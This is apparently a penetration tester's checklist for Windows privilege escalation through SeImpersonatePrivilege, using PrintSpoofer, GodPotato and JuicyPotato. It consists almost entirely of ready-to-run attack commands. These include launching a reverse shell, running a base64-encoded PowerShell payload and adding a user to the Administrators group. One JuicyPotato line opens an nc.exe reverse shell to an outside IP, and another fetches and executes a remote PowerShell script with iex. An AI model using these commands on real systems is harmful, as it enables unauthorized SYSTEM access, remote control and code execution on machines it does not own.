- PrintSpoofer
	From LOCAL/NETWORK SERVICE to SYSTEM by abusing SeImpersonatePrivilege on Windows 10 and Server 2016/2019.
	```
		.\PrintSpoofer64.exe -i -c reverseshell.exe
	```
- Potatoes
	- GodPotato
		- [ ] `Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP' -Recurse | Get-ItemProperty -Name Version -ErrorAction SilentlyContinue | Where-Object { $_.Version -ne $null }`
		- [ ] `./GodPotato.exe -cmd "powershell.exe -e <BASE64-UTF-16LE>"`
		- [ ] `./GodPotato.exe -cmd "net localgroup Administrators <user> /add"`
		- [ ] `net localgroup "Remote Management Users" <user> /add`
	- JuicyPotato
		- [ ] SeImpersonate / SeAssignPrimaryToken
		- [ ] `systeminfo`
		- [ ] `https://ohpe.it/juicy-potato/CLSID/`
		- [ ] `https://github.com/ohpe/juicy-potato/tree/master/CLSID?source=post_page-----fc0104b5a2d2-----------------------------------------`
		- [ ] `GetCLSID.ps1`
		- [ ] `.\Juicy.Potato.x86.exe -t * -p c:\windows\system32\cmd.exe -a "/c C:\Users\apache\Desktop\nc.exe 192.168.45.174 1337 -e cmd.exe" -l 1337 -c "{3c6859ce-230b-48a4-be6c-932c0c202048}"`
		- [ ] `.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *`
